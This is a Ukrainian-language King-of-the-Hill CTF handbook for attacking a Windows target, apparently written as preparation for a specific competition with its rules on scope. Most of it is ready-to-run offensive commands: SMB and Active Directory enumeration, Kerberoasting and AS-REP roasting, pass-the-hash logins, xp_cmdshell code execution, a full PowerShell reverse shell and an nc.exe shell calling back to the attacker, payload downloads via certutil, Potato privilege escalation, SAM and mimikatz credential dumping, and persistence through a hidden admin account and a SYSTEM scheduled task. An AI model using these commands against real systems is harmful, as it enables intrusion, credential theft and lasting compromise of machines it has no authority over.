# BEST CTF '26 — KotH Handbook (WINDOWS ціль)

> **King of the Hill, ціль — Windows.** Стати **Administrator / SYSTEM** → вписати назву команди у king-файл (шлях за правилами, напр. `C:\Users\Administrator\Desktop\king.txt` або `C:\king.txt`). По дорозі збираєш прапорці.
>
> - Ти атакуєш зі **своєї машини** (Linux/WSL з пентест-тулзами). Ціль: `10.0.N0.10`. Твій VPN IP: `10.8.N.x`.
> - `[у себе]` = команда на твоїй Linux-машині · `[ціль]` = у cmd/PowerShell на Windows-цілі.
>
> **Межі (3.3–3.9, моніторинг сильний):** лише своя ціль; не атакуй сусідів з гори; не видаляй сервіси/системні файли/прапорці; не блокуй фаєрволом; без DoS/флуду; **без AI під час гри (3.6 → −30%)**.

**Головна відмінність від Linux:** у Windows ключові порти — **445/139/135 (SMB/RPC), 3389 (RDP), 5985 (WinRM), 88/389 (Kerberos/LDAP), 1433 (MSSQL)**. Саме на них основна робота, а не на 22/80.

---

## 1. VPN (так само)
```bash
sudo wg-quick up ./bestctf26.conf ; sudo wg show ; ip a
ping -n 3 10.0.N0.10   # з Windows; з Linux: ping -c 3
```

## 2. Скан + типові Windows-порти
```bash
[у себе]
nmap -p- --min-rate 10000 -T4 -Pn 10.0.N0.10 -oN fast.txt
nmap -sC -sV -p 135,139,445,88,389,636,3268,3389,5985,1433,80,443 -Pn 10.0.N0.10 -oN deep.txt
```
| Порт | Сервіс | Що робити |
|---|---|---|
| 135 | MSRPC | `rpcclient`, `impacket` |
| 139/445 | SMB/NetBIOS | enum шар, null session, exec (гілка SMB) |
| 88 | Kerberos | → це **контролер домену (DC)**! AS-REP/Kerberoast |
| 389/636/3268 | LDAP | `ldapsearch`, користувачі домену |
| 464 | kpasswd | зміна пароля Kerberos |
| 1433 | MSSQL | `impacket-mssqlclient`, xp_cmdshell |
| 3389 | RDP | `xfreerdp` |
| 5985/5986 | WinRM | `evil-winrm` ← найзручніший вхід |
| 47001, 5357 | WinRM/HTTP | службові |
| 80/443 | IIS | gobuster, .aspx shell |
| 49152+ | динамічний RPC | — |

> Порт **88 відкритий = це Domain Controller** → уся гілка Active Directory (AS-REP roasting, Kerberoasting) стає доступною.

---

## 3. SMB (445/139/135) — головна гілка

### Enum без пароля
```bash
[у себе]
nxc smb 10.0.N0.10                               # netexec (новий crackmapexec): ОС, домен, SMB signing
nxc smb 10.0.N0.10 -u '' -p '' --shares          # null session — шари
nxc smb 10.0.N0.10 -u 'guest' -p '' --shares
smbclient -L //10.0.N0.10/ -N                    # список шар
smbmap -H 10.0.N0.10 -u null                     # права на шарах
enum4linux-ng -A 10.0.N0.10                       # повний enum (юзери, групи, політики)
rpcclient -U '' -N 10.0.N0.10                    # потім: enumdomusers; querydominfo
```
### RID cycling (витягти імена юзерів без кредів)
```bash
nxc smb 10.0.N0.10 -u guest -p '' --rid-brute
```
### З кредами
```bash
nxc smb 10.0.N0.10 -u bob -p 'Passw0rd' --shares
smbclient //10.0.N0.10/share -U bob             # get <file>, recurse ON, mget *
nxc smb 10.0.N0.10 -u bob -p 'Passw0rd' -x 'whoami'   # виконати команду (якщо адмін)
```
→ знайдені креди реюзай на **WinRM, RDP, MSSQL**.

---

## 4. Active Directory (порт 88 відкритий)

```bash
[у себе]
# 1) перебрати юзерів (без кредів):
kerbrute userenum -d DOMAIN.LOCAL --dc 10.0.N0.10 users.txt

# 2) AS-REP roasting — юзери без Kerberos pre-auth → хеш без пароля:
impacket-GetNPUsers DOMAIN.LOCAL/ -usersfile users.txt -no-pass -dc-ip 10.0.N0.10
#   отриманий $krb5asrep$ → john/hashcat → пароль

# 3) Kerberoasting — сервісні акаунти (треба будь-які креди):
impacket-GetUserSPNs DOMAIN.LOCAL/bob:Passw0rd -dc-ip 10.0.N0.10 -request
#   $krb5tgs$ → hashcat -m 13100 → пароль сервісного акаунта (часто адмін)

# 4) мапа домену:
bloodhound-python -d DOMAIN.LOCAL -u bob -p Passw0rd -ns 10.0.N0.10 -c all
ldapsearch -x -H ldap://10.0.N0.10 -b 'DC=domain,DC=local'
```
Крек хешів [у себе]:
```bash
hashcat -m 18200 asrep.hash rockyou.txt      # AS-REP
hashcat -m 13100 kerb.hash rockyou.txt       # Kerberoast
```

---

## 5. WinRM (5985) — найзручніший shell
```bash
[у себе]
nxc winrm 10.0.N0.10 -u bob -p 'Passw0rd'          # перевірити доступ
evil-winrm -i 10.0.N0.10 -u bob -p 'Passw0rd'      # інтерактивний PowerShell
evil-winrm -i 10.0.N0.10 -u bob -H <NTLM-хеш>      # pass-the-hash (без пароля!)
#  всередині evil-winrm: upload file.exe ; download file ; menu
```

## 6. RDP (3389)
```bash
[у себе]
xfreerdp /u:bob /p:'Passw0rd' /v:10.0.N0.10 /cert:ignore /dynamic-resolution
xfreerdp /u:bob /pth:<NTLM-хеш> /v:10.0.N0.10 /cert:ignore   # pass-the-hash
nxc rdp 10.0.N0.10 -u bob -p 'Passw0rd'                       # перевірка
```

## 7. MSSQL (1433)
```bash
[у себе]
impacket-mssqlclient bob:Passw0rd@10.0.N0.10 -windows-auth
# всередині SQL:
SELECT name FROM master.dbo.sysdatabases;
EXEC xp_cmdshell 'whoami';                          # RCE (увімкнути якщо вимкнено):
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
EXEC xp_cmdshell 'whoami';
```

## 8. IIS / веб (80/443)
```bash
[у себе]
gobuster dir -u http://10.0.N0.10 -w common.txt -x aspx,asp,php,txt,config
curl -s http://10.0.N0.10/robots.txt
# upload .aspx web shell якщо дозволено; шукай web.config з кредами
```

## 9. Дивні порти — визнач банером (nmap -sV), далі відповідна гілка.

---

## 10. Foothold — отримати shell + передати файли

### Вхід з кредами (будь-який робочий метод)
```bash
[у себе]
evil-winrm -i 10.0.N0.10 -u bob -p 'Passw0rd'           # WinRM (найкраще)
impacket-psexec bob:Passw0rd@10.0.N0.10                 # SMB → SYSTEM одразу (гучно)
impacket-wmiexec bob:Passw0rd@10.0.N0.10                # тихіше за psexec
impacket-smbexec bob:Passw0rd@10.0.N0.10
# Pass-the-Hash (без пароля, лише NTLM):
impacket-psexec -hashes :<NTLM> bob@10.0.N0.10
nxc smb 10.0.N0.10 -u bob -H <NTLM> -x 'whoami'
```

### Передати файли на ціль (на цілі нема інтернету)
```bash
[у себе] python3 -m http.server 80         # роздати інструменти
[ціль]  certutil -urlcache -split -f http://10.8.N.x/winPEASx64.exe peas.exe
[ціль]  powershell iwr http://10.8.N.x/nc.exe -OutFile nc.exe
[ціль]  powershell (New-Object Net.WebClient).DownloadFile('http://10.8.N.x/f.exe','C:\Windows\Temp\f.exe')
# або через SMB:
[у себе] impacket-smbserver share . -smb2support
[ціль]  copy \\10.8.N.x\share\f.exe
```

### Reverse shell на себе
```bash
[у себе] rlwrap nc -lvnp 4444
[ціль]  powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('10.8.N.x',4444);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=([text.encoding]::ASCII).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$r=$sb+'PS '+(pwd).Path+'> ';$by=([text.encoding]::ASCII).GetBytes($r);$s.Write($by,0,$by.Length);$s.Flush()}"
# або, якщо залила nc.exe:
[ціль]  nc.exe 10.8.N.x 4444 -e cmd.exe
```

---

## 11. Pivot / тунелі (Windows)
Сервіс цілі на `127.0.0.1` ззовні не видно → простягни до себе.
```bash
[ціль]  netstat -ano | findstr LISTENING          # що слухає локально
# ssh -L якщо на цілі є OpenSSH:
[у себе] ssh -L 9000:127.0.0.1:1433 bob@10.0.N0.10
# chisel.exe (залий на ціль):
[у себе] ./chisel server -p 8000 --reverse
[ціль]  chisel.exe client 10.8.N.x:8000 R:9000:127.0.0.1:1433
# netsh (вбудований у Windows):
[ціль]  netsh interface portproxy add v4tov4 listenport=9000 connectaddress=127.0.0.1 connectport=1433
```

---

## 12. Privesc → SYSTEM

> **Як це працює:** усе `[ціль]`, у твоєму shell на Windows. Цикл: **enum → бачиш слабке місце → експлойт → `whoami`**. `nt authority\system` або член Administrators = вийшло.

### 0 · Enum
```powershell
whoami /all                      # SID, групи, ПРИВІЛЕЇ (головне!)
whoami /priv                     # які токен-привілеї увімкнені
systeminfo                       # версія, патчі (для kernel-експлойтів)
ipconfig /all ; net user ; net localgroup administrators
.\winPEASx64.exe                 # автоскан (або PowerUp.ps1, Seatbelt.exe)
```

### 1 · Token impersonation — SeImpersonate (найчастіше на серверах/сервісах)
```powershell
whoami /priv    # бачиш SeImpersonatePrivilege або SeAssignPrimaryTokenPrivilege → Enabled
# → "Potato"-експлойт дає SYSTEM:
.\PrintSpoofer64.exe -i -c cmd         # найнадійніший
.\GodPotato-NET4.exe -cmd "cmd /c whoami"
.\JuicyPotatoNG.exe -t * -p cmd.exe
```

### 2 · SeBackup / SeRestore → дамп хешів
```powershell
whoami /priv    # SeBackupPrivilege Enabled
reg save HKLM\SAM sam.hive ; reg save HKLM\SYSTEM system.hive
# перекинь обидва на себе, тоді [у себе]:
impacket-secretsdump -sam sam.hive -system system.hive LOCAL   # → NTLM хеші → PtH як Administrator
```

### 3 · Сервіс — unquoted path
```powershell
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /iv "C:\Windows"
# шлях без лапок із пробілом (C:\Program Files\...) + writable тека →
# поклади свій .exe так, щоб Windows запустив його замість сервісу; sc stop/start
```

### 4 · Сервіс — слабкі права
```powershell
.\accesschk64.exe -uwcqv "Everyone" *          # сервіси, де ти можеш змінювати конфіг
sc config <svc> binpath= "cmd /c net localgroup administrators <ти> /add"
sc stop <svc> & sc start <svc>
```

### 5 · AlwaysInstallElevated
```powershell
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# обидва = 1 → msiexec /quiet /i evil.msi (msfvenom -f msi) → SYSTEM
```

### 6 · Збережені креди
```powershell
cmdkey /list                                   # збережені паролі → runas /savecred
dir /s /b C:\*unattend.xml C:\*sysprep.xml      # паролі у відкритому вигляді
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"   # DefaultPassword (autologon)
findstr /si password *.xml *.ini *.config *.txt 2>nul
# GPP: шукай Groups.xml у SYSVOL із cpassword → gpp-decrypt
```

### 7 · Scheduled tasks / autoruns
```powershell
schtasks /query /fo LIST /v | findstr /i "Task To Run Run As"
# writable скрипт/exe, що біжить від SYSTEM → підміни
```

### 8 · Credential dump (якщо вже локальний адмін)
```powershell
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
# або дамп lsass → [у себе] pypykatz lsa minidump lsass.dmp
```

### 9 · Kernel / відомі CVE
```powershell
systeminfo       # → [у себе] wesng (Windows Exploit Suggester) по виводу
# PrintNightmare, відомі LPE під конкретний білд; експлойти качай офлайн наперед
```

---

## 13. Захопити вершину + persistence (ОДРАЗУ після SYSTEM/Admin)
```powershell
echo team > C:\Users\Administrator\Desktop\king.txt    # шлях за правилами! не видаляй файл
# persistence для себе:
net user hacker P@ssw0rd123 /add
net localgroup administrators hacker /add
net localgroup "Remote Desktop Users" hacker /add
# увімкнути RDP:
reg add "HKLM\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
# запасний: scheduled task з reverse shell
schtasks /create /tn upd /tr "cmd /c powershell -nop -w hidden -c ..." /sc minute /ru SYSTEM
```

---

## 14. Патч (сервіс живий!)
```powershell
# зміни паролі, якими зайшли інші:
net user Administrator N0w!Changed#
# прибери ЧУЖІ додані акаунти (не системні):
net user <чужий_доданий> /del
# закрий вектор, яким зайшла (напр. вимкни xp_cmdshell, прибери web shell з IIS),
#   але ЗАЛИШ сервіс, що приносить бали, живим і відповідаючим
```
> Правило 3.3: патч закриває діру, але сервіс лишається живим. Знести сервіс = порушення. Нотуй правки.

---

## 15. Моніторинг + вибивання
```powershell
quser                         # або: query user — RDP/консольні сесії (ID, стан)
qwinsta                       # сесії детально
logoff <ID>                   # ВИБИТИ чужу RDP-сесію
net session                   # SMB-сесії до машини
tasklist ; taskkill /PID <PID> /F        # вбити чужий процес/шел
netstat -ano | findstr ESTABLISHED       # чужі зʼєднання
Get-LocalUser ; Get-LocalGroupMember Administrators   # чужі додані адміни?
# якщо тебе вибили → заходь запасним persistence (hacker / RDP / scheduled task)
```
> **НЕ роби (→ бан):** вимкнути/видалити сервіс, видалити прапорці, фаєрвол-блок усього, нескінченний taskkill-цикл, DoS.

---

## 16. Підготувати наперед (офлайн, у себе)
**Linux-тулзи:** `netexec` (nxc) · `impacket` · `evil-winrm` · `kerbrute` · `bloodhound-python` · `hashcat`/`john` · `xfreerdp` · `chisel`
```bash
pipx install impacket ; pipx install netexec ; gem install evil-winrm
sudo apt install -y freerdp2-x11 hashcat john
```
**EXE на ціль** (у папку http.server): `winPEASx64.exe` · `PrintSpoofer64.exe` · `GodPotato` · `JuicyPotatoNG` · `mimikatz.exe` · `nc.exe` · `accesschk64.exe` · `PowerUp.ps1` · `Seatbelt.exe` · `chisel.exe` · `Rubeus.exe`
**Бази:** rockyou.txt · wesng (kernel CVE) · GTFOBins/LOLBAS (lolbas-project.github.io — Windows-аналог GTFOBins).

---

## TL;DR (Windows)
```
VPN → nmap (445/3389/5985/88/1433) → SMB/AD enum (nxc, enum4linux, GetNPUsers) →
креди (AS-REP/Kerberoast/реюз) → shell (evil-winrm / psexec / PtH) →
PRIVESC (whoami /priv → SeImpersonate→Potato / SeBackup→secretsdump / сервіси / креди) →
SYSTEM → king.txt + persistence (hacker-адмін, RDP) → ПАТЧ діри (сервіс живий) →
флаги → МОНІТОР (quser/logoff, net session, Get-LocalGroupMember) → утримувати
```

> **14 листопада під час етапів AI заборонений (3.6).** Це підготовка. Під час гри — сама/командою.
